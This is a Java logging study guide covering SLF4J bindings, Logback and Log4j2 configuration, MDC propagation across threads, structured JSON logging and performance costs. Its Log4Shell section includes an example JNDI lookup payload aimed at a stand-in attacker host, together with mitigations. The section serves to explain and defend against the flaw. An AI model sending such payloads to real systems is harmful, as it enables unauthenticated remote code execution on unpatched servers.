# Java Logging — SLF4J, Logback & Log4j2

## 1. Concept Overview

Java logging is a two-layer system: a **facade** that application and library code calls, and an **implementation** (backend) that actually formats and writes the bytes. **SLF4J** (Simple Logging Facade for Java) is the near-universal facade; **Logback** and **Log4j2** are the two dominant implementations that bind to it, alongside the JDK's built-in **java.util.logging (JUL)**. The split exists because logging is a cross-cutting concern every library must touch, yet a library must never force a specific backend — with its own version constraints and vulnerabilities — onto every application that depends on it.

The lineage explains today's defaults. Log4j 1.x (1999, Ceki Gulcu) was the original popular Java logger; the rigidity of its API, plus the fragility of Jakarta Commons Logging's classloader-based auto-detection, motivated Gulcu to create SLF4J (~2005) as a thin, backend-agnostic facade, and later **Logback** as SLF4J's "native" high-performance implementation. In parallel, the Apache Logging Services project rewrote Log4j from scratch as **Log4j2** (2014), adding a plugin architecture and fully asynchronous **Async Loggers** built on the LMAX Disruptor. Log4j 1.x reached end-of-life in 2015 and must not appear in new code. Every production Java service built since is, in practice, choosing between "SLF4J + Logback" and "SLF4J + Log4j2."

Beyond routing bytes to a file, modern logging must also support **structured (JSON) output** for machine parsing by log aggregators (ELK, Loki), **correlation context** (MDC) so one request's log lines can be reassembled across a distributed system, and enough **performance discipline** — parameterized messages, async appenders — that logging never becomes the bottleneck of the code path it exists to observe.

---

## 2. Intuition

> **One-line analogy**: A logging facade is a wall power outlet — your appliance (application code) plugs into the same universal socket (the SLF4J API) no matter which power plant (Logback, Log4j2, JUL) is actually generating electricity behind the wall.

**Mental model**: Every `log.info(...)` call really answers two separate questions asked by two separate parties. The facade (SLF4J) answers "what is the call site's API?" — one stable interface every library codes against. The implementation (Logback/Log4j2) answers "what actually happens to this message?" — which appenders receive it, how it's formatted, whether it's written synchronously or handed to a queue, and where it ultimately lands (console, file, network). Swapping Logback for Log4j2 should require changing one dependency and one config file — zero application code changes — because no application code ever imported a Logback or Log4j2 class directly.

**Why it matters**: A library that hardcodes a concrete logging implementation forces that implementation onto every application that uses it — multiplied across every library in a dependency tree, this becomes untenable. The facade pattern applied to logging is what lets a Spring Boot application with hundreds of transitive dependencies run all of them through one coherent, centrally-configured pipeline.

**Key insight**: The two most interview-tested traps in Java logging are not about the facade/implementation split in the abstract — they are about where that abstraction **leaks**. First, when two implementations land on the classpath simultaneously, SLF4J's binding resolution becomes non-deterministic (the "multiple bindings" warning) and one backend's configuration silently becomes dead weight. Second, MDC — the mechanism that threads a correlation ID through log lines — is implemented with `ThreadLocal` storage, so the instant work crosses a thread-pool, `CompletableFuture`, or reactive boundary, that context does not automatically follow it. Both bugs compile cleanly, pass code review, and only surface as confusing behavior in production.

---

## 3. Core Principles

- **Facade/implementation separation** — code against `org.slf4j.Logger`; never import `ch.qos.logback.*` or `org.apache.logging.log4j.core.*` from application logic.
- **Parameterized logging over concatenation** — `log.debug("user {} did {}", id, action)` defers formatting until after the level check; string concatenation does not.
- **Fail-safe, non-blocking logging** — a logging call must never crash the request path or become its bottleneck; async appenders exist for exactly this reason.
- **Structured, machine-parseable output** — JSON logs let an aggregator index fields natively instead of relying on fragile regex/grok parsing.
- **Contextual correlation** — MDC (or its reactive/virtual-thread equivalents) ties every log line back to the request, tenant, or batch that produced it.
- **Logger hierarchy + additivity** — centralize verbosity control (per-package levels) without touching code, but understand additivity or you get duplicate lines.
- **Level discipline** — each level (TRACE..ERROR) is a contract about audience and urgency, not a knob to "turn up when confused."
- **Treat log statements as an API surface with security review** — never let secrets, tokens, or PII reach a log line; a war story below shows why this discipline is non-negotiable.
- **Async by default in latency-sensitive paths; sync when durability trumps latency** — a deliberate choice, not a default nobody examined.
- **Defense in depth against attacker-controlled content in messages** — the Log4Shell lesson: never let untrusted input reach a substitution-capable formatter.

---

## 4. Types / Architectures / Strategies

### 4.1 Facade vs. Implementation

| Layer | Artifact | Role |
|-------|----------|------|
| Facade | `slf4j-api` | Stable interface (`Logger`, `LoggerFactory`, `MDC`) every library and application codes against |
| Implementation | `logback-classic` + `logback-core` | SLF4J-native backend; Spring Boot's default |
| Implementation | `log4j-core` + `log4j-slf4j2-impl` | Apache's backend; adds Async Loggers, a plugin system, garbage-free mode |
| Implementation | `java.util.logging` (JUL) | Built into the JDK since 1.4 (2002); weaker ecosystem, rarely used directly in production |
| Bridge | `jul-to-slf4j` | Routes calls made through JUL (JDK internals, some legacy libraries) into SLF4J; requires uninstalling JUL's default handlers via `SLF4JBridgeHandler.install()` |
| Legacy (do not use) | `log4j` 1.x | EOL since 2015; unpatched CVEs; migrate any remaining usage immediately |

A given JVM has exactly one facade and, ideally, exactly one implementation bound to it — see the "multiple bindings" diagram in §5 for what happens when that invariant breaks.

### 4.2 Logger Hierarchy & Additivity

Loggers are named hierarchically by dot-separated package/class name (`com.payflow.payments.OrderService` is a child of `com.payflow.payments`, which is a child of `com.payflow`, which is a child of the unnamed `root`). Each logger can have its own level and its own appenders. **Additivity** (default `true`) means a logger's events also propagate to every ancestor's appenders — turn it off (`additivity="false"`) on any logger that has its own dedicated appender to avoid duplicate output.

### 4.3 Appender Types

| Appender | Behavior |
|----------|----------|
| `ConsoleAppender` | Writes to stdout/stderr — the only sink that matters inside a container, where the platform's log driver takes over |
| `RollingFileAppender` | Writes to a file, rotated by a time- and/or size-based policy |
| `AsyncAppender` (Logback) / Async Loggers (Log4j2) | Hands the event to a queue or ring buffer; a background thread does the real I/O |
| Socket / Kafka appender | Ships events directly over the network to a collector, bypassing local disk entirely |

### 4.4 Log4j2 Architecture — Loggers, Appenders, Layouts, Filters, Plugins

Log4j2 generalizes the same Logger -> Appender pipeline with a **plugin system** (`@Plugin` annotation) that lets you write custom Appenders, Layouts, and Filters without touching the core. Two distinct "async" mechanisms exist and are frequently confused:

- **`AsyncAppender`** — like Logback's, wraps a *synchronous* appender with a `BlockingQueue`; only the I/O is deferred.
- **Async Loggers** — the entire logging call (including message formatting) runs through the **LMAX Disruptor**, a lock-free ring buffer, bypassing `synchronized` blocks entirely. This is the headline Log4j2 feature and the source of its throughput numbers (§6).

### 4.5 Structured (JSON) Logging Strategies

| Backend | Mechanism |
|---------|-----------|
| Logback | `net.logstash.logback.encoder.LogstashEncoder` (or `LoggingEventCompositeJsonEncoder` for custom field sets) |
| Log4j2 | Built-in `JsonTemplateLayout`, with ready-made Elastic Common Schema (ECS) and GELF templates |

Field names are typically standardized against a shared schema (ECS is the most common) so logs from different services can be joined and filtered consistently in the aggregator.

### 4.6 MDC & Context Propagation Strategies

| Strategy | Mechanism |
|----------|-----------|
| Plain MDC | `ThreadLocal<Map<String,String>>`; correct only while the whole request stays on one thread |
| Manual capture/restore | Snapshot on the submitting thread, restore inside the pooled task, clear in `finally` |
| Task decorator | A reusable `Runnable`/`Callable` wrapper (or Spring's `TaskDecorator`) that automates the capture/restore |
| Reactor `Context` | Immutable context riding the reactive subscription instead of any thread — see [Reactive Programming](../reactive_programming/reactive_programming.md) |
| `ScopedValue` (JEP 506, final in Java 25) | Structured, immutable, scoped to a call tree; composes with `StructuredTaskScope` — see [Structured Concurrency & Loom](../structured_concurrency_and_loom/structured_concurrency_and_loom.md) |

---

## 5. Architecture Diagrams

### SLF4J Facade -> Binding -> Appenders -> Sinks

```mermaid
flowchart TD
    APP(["Application code\nlog.info(...), log.debug(...)"])
    API["SLF4J API\norg.slf4j.Logger interface"]
    BIND{"Classpath binding\nServiceLoader finds SLF4JServiceProvider"}
    LOGBACK["Logback Classic\nLogger / Appender / Encoder"]
    LOG4J2["Log4j2 Core\nvia log4j-slf4j2-impl"]
    JUL(["java.util.logging calls\nvia jul-to-slf4j bridge"])
    CONSOLE["Console appender"]
    FILE["Rolling file appender"]
    ASYNC["Async appender / logger\nbounded queue or Disruptor ring buffer"]
    NET["Socket / Kafka appender"]
    SINK1(["stdout - container log driver"])
    SINK2(["log files on disk"])
    SINK3(["ELK / Loki / Splunk"])

    APP --> API --> BIND
    JUL -.->|"legacy bridge"| API
    BIND -->|"one provider found"| LOGBACK
    BIND -.->|"alternate backend"| LOG4J2
    LOGBACK --> CONSOLE
    LOGBACK --> FILE
    LOGBACK --> ASYNC
    ASYNC --> NET
    CONSOLE --> SINK1
    FILE --> SINK2
    NET --> SINK3
```

SLF4J is a single, fixed API — only the binding-resolution step (§6) determines which concrete engine actually runs, and that engine's appenders determine the final sink. Nodes are intentionally left uncolored: the reader auto-tints an uncolored flowchart, but mixing in even one authored color renders the whole diagram flat gray.

### Facade vs. Implementation — Classpath Binding

```
LoggerFactory.getLogger(MyClass.class) — one call site; the CLASSPATH decides the binding

Healthy classpath — exactly one provider found:
  slf4j-api.jar                   (facade — interfaces only, no logging engine)
  logback-classic.jar             (the ONLY provider on the classpath)
    -> ServiceLoader finds 1 match -> binds to Logback -> logback.xml drives everything

Conflicting classpath — two providers found:
  slf4j-api.jar                   (facade)
  logback-classic.jar             (provider #1)
  log4j-slf4j2-impl.jar           (provider #2, e.g. pulled in transitively)
    -> ServiceLoader finds 2 matches -> prints "multiple bindings", lists both jars
    -> binds to ONE of them (order not guaranteed across JVMs/classloaders)
    -> the OTHER jar's config file (logback.xml or log4j2.xml) is now dead weight -
       editing it changes nothing, with no error telling you why
```

The facade never changes; only the number of providers on the classpath decides whether logging behaves predictably or silently ignores half your configuration (§10, §12).

### Request Lifecycle — MDC, Log Call, Async Appender, File

```mermaid
sequenceDiagram
    participant Client
    participant Filter as MDC Filter (servlet)
    participant Service as OrderService
    participant Logger as SLF4J Logger
    participant Queue as Async queue / Disruptor
    participant Worker as Appender worker thread
    participant File as app.log (JSON)

    Client->>Filter: HTTP request
    Filter->>Filter: MDC.put("requestId", uuid)
    Filter->>Service: chain.doFilter()
    Service->>Logger: log.info("charge {}", orderId)
    Logger->>Queue: enqueue event (message + copied MDC map)
    Queue-->>Service: returns immediately, non-blocking
    Queue->>Worker: dequeue event (background thread)
    Worker->>Worker: format via JSON encoder/layout
    Worker->>File: append formatted line
    Service-->>Filter: response
    Filter->>Filter: MDC.clear()
    Filter-->>Client: HTTP response
```

The request thread only ever touches the queue/ring buffer — never the disk. The append to `app.log` happens later, on a separate worker thread, which is exactly why async logging removes I/O latency from the request path (§6, §8).

### MDC Is Thread-Local — Lost Across a Pool Boundary

```
MDC lives on the Thread object (ThreadLocal) - not on the request or the task

Request thread R1 (handles the HTTP call)
  MDC map: { requestId: "abc-123" }
  executor.submit(runnable)      <- hands off code only; the MDC map does NOT travel

Pool worker thread W7 (long-lived, reused across many unrelated tasks)
  BEFORE the fix, W7's own MDC map when the task actually runs:
    fresh thread   -> MDC map: {}                       context LOST (blank id)
    reused thread  -> MDC map: { requestId: "xyz-999" }  context LEAKED (stale id)
  log.info("reconciling txn {}", id)   logs with a missing or WRONG requestId

  AFTER the fix - snapshot on R1, restore on W7, always clear in finally:
    Map<String,String> ctx = MDC.getCopyOfContextMap();  // snapshot on R1
    pool.submit(() -> {
        MDC.setContextMap(ctx);                          // restore on W7
        try     { reconcile(txn); }                       // now logs the right id
        finally { MDC.clear(); }                          // never leaks to next task
    });
```

Thread pools recycle `Thread` objects across unrelated tasks, so whatever a worker's `ThreadLocal` held before is still there when the next task starts — this single fact is the root cause of nearly every "wrong correlation ID in Kibana" incident (§10, §12). See [Concurrency](../concurrency/concurrency.md) for the underlying thread-pool mechanics.

---

## 6. How It Works — Detailed Mechanics

### SLF4J Binding Resolution

SLF4J uses the standard Java `ServiceLoader` mechanism: any jar that ships a `META-INF/services/org.slf4j.spi.SLF4JServiceProvider` file is a candidate provider. When exactly one candidate exists, that is the binding, and the whole question is invisible. When more than one exists, SLF4J logs a startup warning naming every provider found and then picks one by `ServiceLoader` iteration order, which is not guaranteed stable across JVMs or classloaders.

```
SLF4J: Class path contains multiple SLF4J providers.
SLF4J: Found provider [ch.qos.logback.classic.spi.LogbackServiceProvider]
SLF4J: Found provider [org.apache.logging.slf4j.SLF4JProvider]
SLF4J: See https://www.slf4j.org/codes.html#multiple_bindings for an explanation.
SLF4J: Actual provider is of type [ch.qos.logback.classic.spi.LogbackServiceProvider]
```

The fix is always dependency hygiene, not configuration: exclude the unwanted backend's starter/jar. In Maven/Gradle terms, adding a Log4j2 starter to a Spring Boot project without first excluding `spring-boot-starter-logging` (which pulls in Logback) produces exactly this warning.

### Parameterized Logging — Broken, Fixed, and When a Guard Still Helps

```java
// BROKEN - eager string concatenation runs on every call, regardless of level
log.debug("Processing order " + orderId + " for user " + userId
        + ": " + order.toVerboseString());
// Costs paid on EVERY invocation even when DEBUG is disabled:
//   1. String concatenation (StringBuilder allocation + appends)
//   2. order.toVerboseString() always executes, whether or not anything is logged

// FIXED - parameterized logging: SLF4J only formats the message if DEBUG is enabled
log.debug("user {} did {}", id, action);
// The {} placeholders are substituted AFTER Logback/Log4j2 has already checked
// whether this logger is enabled for DEBUG. Cheap, already-computed values like
// id/action cost nothing extra when the level is disabled - no isDebugEnabled()
// guard needed for this common case.

// STILL BROKEN - Java evaluates method ARGUMENTS before calling log.debug(),
// so this line always executes toVerboseString(), no matter the log level:
log.debug("order detail: {}", order.toVerboseString());

// FIX 1 - the classic guard, needed because the ARGUMENT itself is expensive
if (log.isDebugEnabled()) {
    log.debug("order detail: {}", order.toVerboseString());
}

// FIX 2 - SLF4J 2.x fluent API defers the supplier until the level check passes
log.atDebug().addArgument(order::toVerboseString).log("order detail: {}");

// FIX 3 - Log4j2 native lambda support (using the Log4j2 API directly)
logger.debug("order detail: {}", (Supplier<?>) order::toVerboseString);
```

The rule of thumb: parameterized `{}` defers *formatting*, not *argument evaluation*. A guard (or a lazy `Supplier`) is only necessary when producing the argument itself does real work.

### Logback Internals — Hierarchy, Additivity, Rolling Policies, AsyncAppender

```xml
<!-- logback.xml -->
<configuration>
    <appender name="STDOUT" class="ch.qos.logback.core.ConsoleAppender">
        <encoder class="ch.qos.logback.classic.encoder.PatternLayoutEncoder">
            <pattern>%d{ISO8601} [%thread] %-5level %logger{36} [%X{requestId}] - %msg%n</pattern>
        </encoder>
    </appender>

    <appender name="FILE" class="ch.qos.logback.core.rolling.RollingFileAppender">
        <file>logs/app.log</file>
        <rollingPolicy class="ch.qos.logback.core.rolling.SizeAndTimeBasedRollingPolicy">
            <fileNamePattern>logs/app-%d{yyyy-MM-dd}.%i.log.gz</fileNamePattern>
            <maxFileSize>100MB</maxFileSize>
            <maxHistory>30</maxHistory>
            <totalSizeCap>10GB</totalSizeCap>
        </rollingPolicy>
        <encoder class="net.logstash.logback.encoder.LogstashEncoder"/> <!-- JSON -->
    </appender>

    <appender name="ASYNC_FILE" class="ch.qos.logback.classic.AsyncAppender">
        <appender-ref ref="FILE"/>
        <queueSize>512</queueSize>
        <discardingThreshold>102</discardingThreshold> <!-- free places, not percent: drop below WARN when fewer are left -->
        <neverBlock>false</neverBlock>                <!-- block caller, don't lose events -->
        <includeCallerData>false</includeCallerData>  <!-- caller data costs 10-20x; off in prod -->
    </appender>

    <logger name="com.payflow.payments" level="DEBUG" additivity="false">
        <appender-ref ref="ASYNC_FILE"/>
    </logger>

    <root level="INFO">
        <appender-ref ref="STDOUT"/>
        <appender-ref ref="ASYNC_FILE"/>
    </root>
</configuration>
```

`additivity="false"` on `com.payflow.payments` stops its events from also flowing up to `root`'s appenders — without it, every line under that package would be written twice (once by its own appender, once by root's). `discardingThreshold` and `neverBlock` are a deliberate latency-vs-durability dial, not a default to leave unexamined (§8, §10).

**In plain terms.** "`queueSize` is how many log events may sit un-written at once, and `discardingThreshold` is how many of those places are kept for WARN and ERROR only, so the two numbers together decide, in advance, exactly which events you are willing to lose during an incident."

Reading them as a loss policy rather than a tuning knob is the point. The defaults already encode a decision; the only question is whether the team made it deliberately.

| Symbol | What it is |
|--------|------------|
| `queueSize` | Capacity of the bounded queue in events, not bytes. Default 256; 512 above |
| `discardingThreshold` | A count of free places, not a percent. With fewer free places than this, TRACE/DEBUG/INFO are discarded. Default `queueSize / 5` (102 here), and `0` discards nothing |
| drop point | `queueSize - threshold + 1`: the depth from which TRACE/DEBUG/INFO are discarded |
| `neverBlock` | What happens at 100% full: `false` blocks the caller (durability), `true` drops the event (latency) |

**Walk one example.** The config above (`queueSize=512`, `discardingThreshold=102`, which is also the default for this size):

```
  default threshold   = 512 / 5       = 102 free places
  drop point          = 512 - 102 + 1 = 411 events   (80% full)

  behaviour by queue depth
      0 - 410 events   -> everything enqueued, all levels
    411 - 511 events   -> TRACE/DEBUG/INFO silently discarded, WARN/ERROR still queued
          512 events   -> neverBlock=false: the CALLING thread blocks until a slot frees
                          neverBlock=true : the event is dropped, whatever its level

  how fast the queue can fill (Section 14's 500 RPS API)
    at 1 log line per request  =   500 events/second
      411 events / 500 per sec = 0.82 s before INFO starts disappearing
      512 events / 500 per sec = 1.02 s until the queue is full, if all lines are WARN or ERROR

  -> a disk stall of ONE SECOND is enough to start losing INFO lines
```

A value of 20 in this file does not mean 20 percent: it means 20 free places, so INFO would be dropped only from 493 events on.

<!-- clip queue-drops-info-first -->

**Why this is the war story in Section 10.** The queue is sized in events, but the failure is measured in seconds of downstream stall — and 512 events at production rates is under a second of buffer. That is the arithmetic behind alerting on queue *depth* rather than on dropped-event counts: by the time events are being dropped, the evidence you wanted is already gone.

### Log4j2 Internals — Async Loggers via the LMAX Disruptor

```xml
<!-- log4j2.xml -->
<Configuration status="WARN">
    <Appenders>
        <Console name="Console">
            <PatternLayout pattern="%d{ISO8601} [%t] %-5level %logger{36} [%X{requestId}] - %msg%n"/>
        </Console>
        <RollingFile name="RollingFile" fileName="logs/app.log"
                     filePattern="logs/app-%d{yyyy-MM-dd}-%i.log.gz">
            <JsonTemplateLayout eventTemplateUri="classpath:EcsLayout.json"/>
            <Policies>
                <TimeBasedTriggeringPolicy/>
                <SizeBasedTriggeringPolicy size="100 MB"/>
            </Policies>
            <DefaultRolloverStrategy max="30">
                <Delete basePath="logs" maxDepth="1">
                    <IfAccumulatedFileSize exceeds="10 GB"/>
                </Delete>
            </DefaultRolloverStrategy>
        </RollingFile>
    </Appenders>
    <Loggers>
        <AsyncLogger name="com.payflow.payments" level="DEBUG" additivity="false">
            <AppenderRef ref="RollingFile"/>
        </AsyncLogger>
        <Root level="INFO">
            <AppenderRef ref="Console"/>
            <AppenderRef ref="RollingFile"/>
        </Root>
    </Loggers>
</Configuration>
```

Unlike Logback's single `totalSizeCap` attribute, Log4j2 caps total disk usage via a `Delete` action with `IfAccumulatedFileSize` inside `DefaultRolloverStrategy` — an easy detail to miss and a real "silently fills the disk" trap (§10).

Two async modes exist. **Mixed** (shown above) — `<AsyncLogger>`/`<AsyncRoot>` tags on specific loggers, coexisting with plain `<Logger>`/`<Root>` — needs no extra configuration beyond the `com.lmax:disruptor` dependency. **All Async** routes every logger through the Disruptor by setting the system property `-Dlog4j2.contextSelector=org.apache.logging.log4j.core.async.AsyncLoggerContextSelector`, using only plain `<Logger>`/`<Root>` tags in the config. Instead of a `synchronized` block guarding shared appender state, the calling thread publishes its event into a pre-allocated ring-buffer slot with a single lock-free CAS, and one background thread consumes events in order and performs the actual formatting/I/O. Log4j2's own published benchmarks show Async Loggers sustaining throughput in the **millions of messages per second** on multi-core hardware — roughly an order of magnitude above a synchronous file appender doing a disk write per call, which directly blocks the calling (often request-handling) thread on every I/O operation.

Log4j2 also supports **lazy `Supplier` logging** natively, independent of the SLF4J facade's fluent API shown above:

```java
import org.apache.logging.log4j.util.Supplier;

// Only invoked if DEBUG is enabled - no isDebugEnabled() guard needed
logger.debug("expensive state: {}", (Supplier<?>) () -> computeExpensiveDiagnostics());
```

### MDC & Thread-Pool Propagation — the Full Fix

The `ExecutorService`/`CompletableFuture` case, matching the diagram in §5:

```java
ExecutorService pool = Executors.newFixedThreadPool(16);

// BROKEN
void reconcileBatch(String batchId, List<Transaction> txns) {
    MDC.put("reconciliationBatchId", batchId);
    for (Transaction t : txns) {
        pool.submit(() -> {
            // On the pool worker thread, MDC is EMPTY (fresh thread) or STALE
            // (whatever the PREVIOUS task on this thread left behind)
            log.info("Reconciling txn {}", t.id());  // wrong/missing batchId in Kibana
            reconcile(t);
        });
    }
    MDC.clear();
}

// FIXED - snapshot on the submitting thread, restore on the worker, always clear
void reconcileBatchFixed(String batchId, List<Transaction> txns) {
    MDC.put("reconciliationBatchId", batchId);
    Map<String, String> context = MDC.getCopyOfContextMap();      // snapshot
    for (Transaction t : txns) {
        pool.submit(() -> {
            Map<String, String> previous = MDC.getCopyOfContextMap();
            if (context != null) MDC.setContextMap(context); else MDC.clear();
            try {
                log.info("Reconciling txn {}", t.id());           // correct batchId
                reconcile(t);
            } finally {
                if (previous != null) MDC.setContextMap(previous); else MDC.clear();
            }
        });
    }
    MDC.clear();
}
```

The pattern is worth wrapping once, rather than repeating at every call site:

```java
static Runnable wrapWithMdc(Runnable task) {
    Map<String, String> context = MDC.getCopyOfContextMap();
    return () -> {
        Map<String, String> previous = MDC.getCopyOfContextMap();
        if (context != null) MDC.setContextMap(context); else MDC.clear();
        try {
            task.run();
        } finally {
            if (previous != null) MDC.setContextMap(previous); else MDC.clear();
        }
    };
}
// usage: pool.submit(wrapWithMdc(() -> reconcile(t)));
```

Spring formalizes exactly this as a `TaskDecorator` on `ThreadPoolTaskExecutor`:

```java
class MdcTaskDecorator implements TaskDecorator {
    @Override
    public Runnable decorate(Runnable runnable) {
        Map<String, String> context = MDC.getCopyOfContextMap();
        return () -> {
            try {
                if (context != null) MDC.setContextMap(context);
                runnable.run();
            } finally {
                MDC.clear();
            }
        };
    }
}
// threadPoolTaskExecutor.setTaskDecorator(new MdcTaskDecorator());
```

`CompletableFuture` has the identical problem, since `supplyAsync`/`runAsync` also run on a pool thread:

```java
Map<String, String> context = MDC.getCopyOfContextMap();
CompletableFuture.supplyAsync(() -> {
    if (context != null) MDC.setContextMap(context);
    try {
        return chargeCard(order);
    } finally {
        MDC.clear();
    }
}, executor);
```

**Reactive pipelines (Project Reactor / WebFlux)** sidestep the problem entirely rather than patching it: Reactor's `Context` is immutable and rides the reactive `Subscription`, not any particular thread, so it survives hops across `Schedulers` without any `ThreadLocal` copying. Bridge it back to MDC at logging time with `Hooks.enableAutomaticContextPropagation()` plus the `micrometer-context-propagation` library, which snapshots `Context` values into MDC immediately before each log call. See [Reactive Programming](../reactive_programming/reactive_programming.md).

**Virtual threads and `ScopedValue`**: virtual threads do not fix the MDC problem by themselves — MDC is still `ThreadLocal`, and manual capture/restore does not scale cleanly to millions of short-lived virtual threads. The structured-concurrency-native answer is `ScopedValue` (JEP 506, final in Java 25): an immutable value bound for the dynamic extent of a call tree (typically a `StructuredTaskScope`), automatically visible to every child task spawned within that scope with no manual copying, and automatically unbound when the scope exits. See [Structured Concurrency & Loom](../structured_concurrency_and_loom/structured_concurrency_and_loom.md) for the full mechanics.

### Structured (JSON) Logging in Practice

```json
{
  "@timestamp": "2026-07-07T14:22:31.884Z",
  "level": "INFO",
  "logger": "com.payflow.payments.OrderService",
  "message": "Reconciling txn",
  "requestId": "abc-123",
  "reconciliationBatchId": "batch-2026-07-07",
  "orderId": 88231,
  "thread": "pool-2-thread-7"
}
```

**Stated plainly.** "One log line has a size, and log volume is nothing more than that size multiplied by lines-per-second multiplied by seconds of retention — which is why a structured line's field count is a budget decision, not just a formatting preference."

Doing the multiplication once, up front, is what separates a retention policy from a surprise invoice. Each extra field costs its own bytes on every line, forever.

| Symbol | What it is |
|--------|------------|
| line size | Bytes of one serialized event. Fixed field names are paid on every single line |
| lines/sec | `RPS x lines_per_request` — the multiplier most teams underestimate |
| `86,400` | Seconds per day, converting a rate into a daily volume |
| retention | Days kept. Hot (indexed, expensive) and cold (compressed object storage) are budgeted separately |

**Walk one example.** The JSON event above, at the Section 14 scenario's 500 RPS:

```
  line size (the sample above, compact, no pretty-printing)
    = 237 bytes

  lines per second
    at 1 log line per request  = 500 x 1 =   500 lines/sec
    at 3 log lines per request = 500 x 3 = 1,500 lines/sec

  daily volume at 3 lines/request
    lines/day  = 1,500 x 86,400 = 129,600,000 lines
    bytes/day  = 129,600,000 x 237 = 30,715,200,000 bytes
               = 30.72 GB/day of raw JSON

  against the scenario's stated retention
    30 days hot   = 30.72 x 30  =    922 GB = 0.92 TB indexed in Elasticsearch
    365 days cold = 30.72 x 365 = 11,213 GB = 11.2 TB before compression
    gzipped ~10x  = ~1.1 TB in object storage

  the nightly batch, separately
    2,000,000 transactions x 1 line x 237 bytes = 474 MB per run
```

Note what one field costs. Adding a single 40-byte field to every line adds `40 x 129,600,000 = 5.2 GB/day`, or 1.9 TB/year — from one field. That is the concrete reason the `includeCallerData` and level-discipline rules below are framed as cost decisions rather than style preferences.

Every field above is independently indexable by Elasticsearch/Loki the moment it is ingested — no regex parsing at query time. A plaintext line like `2026-07-07 INFO Reconciling txn 88231` would need a fragile grok pattern to recover `orderId=88231` as a queryable field. Field names are typically standardized against Elastic Common Schema (ECS) so logs from unrelated services can be joined on the same field names.

### Levels — TRACE Through ERROR, and What NOT to Log

| Level | Audience | Typical content |
|-------|----------|-----------------|
| TRACE | Developer, local debugging only | Per-iteration detail, rarely enabled anywhere |
| DEBUG | Developer diagnosing a specific issue | Enough detail to reproduce a bug; safe to enable per-package temporarily in production |
| INFO | Operators, normal visibility | Coarse lifecycle events — service started, batch of N completed |
| WARN | Operators, recoverable problem | A retry succeeded, a fallback was used, a deprecated path was hit |
| ERROR | On-call, needs investigation | A failed operation, typically paired with an alert |

A practical test: if enabling a level in production for a week would double the log storage bill without helping anyone answer a real question, it is the wrong level for that message.

**Never log**: passwords, API keys, tokens, session cookies, full payment card numbers/CVVs, or unredacted PII (SSNs, full names paired with contact info). Enforce this with masking utilities applied before a value ever reaches a log call, redaction filters at the appender layer as a second line of defense, and static-analysis or tests that fail the build if a known-sensitive field name is passed directly into a log statement.

### Log4Shell (CVE-2021-44228) — Mechanics

Log4j2 versions up to 2.14.1 (and, less severely, back to 2.0-beta9) interpolate `${...}` **lookup** syntax found anywhere inside a *logged message*, not just inside configuration files. The `JndiLookup` plugin resolves `${jndi:...}` at format time — including when the substring originates from attacker-controlled input that an application logs verbatim:

```java
// VULNERABLE on Log4j2 <= 2.14.1
String userAgent = request.getHeader("User-Agent");   // attacker controls this string
logger.error("Rejected request from: {}", userAgent);
// If userAgent = "${jndi:ldap://attacker.example.com/a}", Log4j2's message
// formatter resolves the JNDI lookup, contacts the attacker's LDAP server,
// fetches a remote Java class, and executes it - unauthenticated RCE.
```

**Blast radius**: CVSS 10.0, the maximum possible score. Log4j2 is one of the most deeply transitive dependencies in the Java ecosystem — bundled inside application servers, cloud consoles, enterprise frameworks, and consumer products (Minecraft Java Edition's chat-triggered exploitation was the most widely reported instance) — so a single flaw in a logging library became a simultaneous critical incident for an enormous and heterogeneous set of unrelated systems within hours of public disclosure (December 9, 2021).

**Mitigation and fixes** (fastest to most complete):

```
Immediate, no redeploy:  -Dlog4j2.formatMsgNoLookups=true          (only works on >= 2.10.0)
Immediate, no redeploy:  remove org/apache/logging/log4j/core/lookup/JndiLookup.class from the jar
Proper fix:              upgrade to the current 2.x release (the cluster was closed in 2.17.1)
```

2.17.1 is the floor, not the target: today's supported line is Log4j 2.26.x, and pinning to the exact version that closed a four-year-old CVE cluster only means the next one finds you unpatched. The floor is 2.17.1 rather than 2.15.0 because the incident was a cluster of four CVEs discovered in quick succession: **CVE-2021-44228** (the original RCE), **CVE-2021-45046** (the 2.15.0 fix was incomplete for certain non-default configurations), **CVE-2021-45105** (a denial-of-service via uncontrolled recursion in lookups, fixed in 2.17.0), and **CVE-2021-44832** (a lower-severity RCE via JDBC Appender requiring attacker control of the logging configuration, fixed in 2.17.1). Log4j 1.x is **not** vulnerable to this specific flaw — it never had message-level lookup substitution — but it is not a safe fallback: it reached EOL in 2015 and has its own unpatched deserialization CVEs.

### Performance — Sync vs. Async, Caller Data, Throwable Cost

A **synchronous** appender performs its I/O (disk write, network send) inline, on the calling thread, before the log call returns — meaning a slow disk or a saturated network directly adds to request latency. An **async** appender/logger hands the event to a queue or ring buffer and returns immediately, moving the I/O cost onto a background thread; the trade is a bounded window of potential event loss if the process crashes before the queue drains.

`includeCallerData` (Logback) / equivalent caller-location capture (Log4j2) costs roughly **10-20x** a plain log call, because the only way to recover "which line called this" is to construct a stack-walking `Throwable` and inspect its frames — real, measurable overhead multiplied across every call site. Leave it `false` in production; enable it only while actively debugging.

**What it means.** "A 10-20x multiplier on something that was already cheap is still cheap per call — the reason caller data matters is that you pay it on every log line in the process, so the honest unit is CPU-seconds per second, not microseconds per call."

Multipliers are how this setting gets waved through in review ("it's only microseconds"). Rates are how it shows up in a flame graph a month later.

| Symbol | What it is |
|--------|------------|
| base cost | Time for a plain, already-formatted log call — roughly a microsecond on modern hardware |
| 10-20x | The caller-data multiplier, from constructing a `Throwable` and walking its frames |
| lines/sec | Total log lines the process emits per second, across all threads and levels |
| `delta x lines/sec` | Added CPU-seconds per wall-clock second — the same "cores burned" unit used throughout this repo |

**Walk one example.** The Section 14 API at 500 RPS and 3 log lines per request:

```
  base                = 1 us per log call
  with caller data    = 10x -> 10 us     |  20x -> 20 us
  added per call      =       9 us       |        19 us

  lines/sec           = 500 x 3 = 1,500

  added CPU per second
    at 10x            = 0.000009 x 1,500 = 0.0135 CPU-s/s = 1.4% of one core
    at 20x            = 0.000019 x 1,500 = 0.0285 CPU-s/s = 2.9% of one core

  the same setting on the batch job, if it logged per transaction at 2,000 lines/sec
    at 20x            = 0.000019 x 2,000 = 0.038 CPU-s/s

  and the second, hidden cost inside an async appender
    the stack walk must happen on the CALLING thread before the event can be
    enqueued -- so caller data drags synchronous work back onto exactly the
    thread the async appender existed to protect
```

